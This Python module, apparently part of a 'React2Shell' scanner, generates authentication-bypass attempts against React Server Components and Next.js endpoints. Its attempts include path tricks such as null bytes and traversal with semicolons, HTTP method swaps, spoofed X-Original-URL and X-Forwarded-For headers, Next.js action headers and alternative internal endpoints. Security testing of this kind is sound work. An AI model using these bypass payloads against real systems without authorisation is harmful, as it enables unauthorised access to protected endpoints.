"""
Auth bypass techniques for React2Shell scanner
"""

from typing import List, Tuple, Dict
from urllib.parse import urlparse


def generate_auth_bypass_attempts(base_url: str, endpoint: str) -> List[Tuple[str, str, str, Dict[str, str]]]:
    """
    Generate various auth bypass attempts for testing RSC endpoints.
    
    Returns list of (description, method, url, extra_headers) tuples.
    
    Args:
        base_url: Base URL of the target
        endpoint: RSC endpoint to test
        
    Returns:
        List of bypass attempts as tuples
    """
    parsed = urlparse(base_url)
    host = parsed.netloc
    scheme = parsed.scheme
    
    bypasses: List[Tuple[str, str, str, Dict[str, str]]] = []
    
    # === PATH MANIPULATION ===
    path_variations = [
        (f"{endpoint}/", "Trailing slash"),
        (f"{endpoint}.", "Trailing dot"),
        (f"{endpoint}%00", "Null byte"),
        (f"{endpoint}%20", "Trailing space (encoded)"),
        (f"//{endpoint}", "Double slash prefix"),
        (f"{endpoint}//", "Double slash suffix"),
        (f"{endpoint}/.", "Slash-dot suffix"),
        (f"{endpoint}..;/", "Path traversal semicolon"),
        (f"{endpoint}%2f", "Encoded slash suffix"),
        (endpoint.upper(), "Uppercase path"),
        (endpoint.replace('_', '%5f'), "Encoded underscore"),
        (f"{endpoint}?", "Empty query string"),
        (f"{endpoint}#", "Empty fragment"),
        (f"{endpoint};", "Semicolon suffix"),
    ]
    
    for path, desc in path_variations:
        url = f"{scheme}://{host}{path}"
        bypasses.append((f"Path: {desc}", "POST", url, {}))
    
    # === METHOD VARIATION ===
    base_test_url = f"{scheme}://{host}{endpoint}"
    for method in ["GET", "PUT", "PATCH", "OPTIONS"]:
        bypasses.append((f"Method: {method}", method, base_test_url, {}))
    
    # === HEADER INJECTION (Reverse Proxy Bypass) ===
    header_bypasses = [
        {"X-Original-URL": endpoint},
        {"X-Rewrite-URL": endpoint},
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Forwarded-Host": "localhost"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Custom-IP-Authorization": "127.0.0.1"},
        {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "localhost"},
        {"Host": "localhost"},
        {"X-Host": "localhost"},
        {"X-Forwarded-Server": "localhost"},
        {"X-HTTP-Host-Override": "localhost"},
        {"Forwarded": "for=127.0.0.1;host=localhost"},
    ]
    
    for headers in header_bypasses:
        header_desc = ", ".join(f"{k}={v}" for k, v in headers.items())
        bypasses.append((f"Header: {header_desc[:50]}", "POST", base_test_url, headers))
    
    # === CONTENT-TYPE VARIATION ===
    content_types = [
        "application/json",
        "application/x-www-form-urlencoded",
        "text/plain",
        "application/xml",
        "",  # No content-type
    ]
    
    for ct in content_types:
        ct_desc = ct if ct else "(none)"
        bypasses.append((f"Content-Type: {ct_desc}", "POST", base_test_url, {"Content-Type-Override": ct}))
    
    # === NEXT.JS SPECIFIC ===
    nextjs_headers = [
        {"Next-Action": ""},
        {"Next-Action": "__next_action__"},
        {"Next-Router-State-Tree": "[]"},
        {"RSC": "1"},
        {"Next-Router-Prefetch": "1"},
    ]
    
    for headers in nextjs_headers:
        header_desc = ", ".join(f"{k}={v}" for k, v in headers.items())
        bypasses.append((f"Next.js: {header_desc}", "POST", base_test_url, headers))
    
    # === ALTERNATIVE ENDPOINTS ===
    alt_endpoints = [
        "/api/__nextjs_action",
        "/__nextjs_original-stack-frame",
        "/_next/data/development/index.json",
        "/_next/data/BUILD_ID/index.json",
        "/api/rsc",
        "/api/invoke",
        "/_next/rsc/",
        "/_rsc",
    ]
    
    for alt_ep in alt_endpoints:
        url = f"{scheme}://{host}{alt_ep}"
        bypasses.append((f"Endpoint: {alt_ep}", "POST", url, {}))
    
    return bypasses

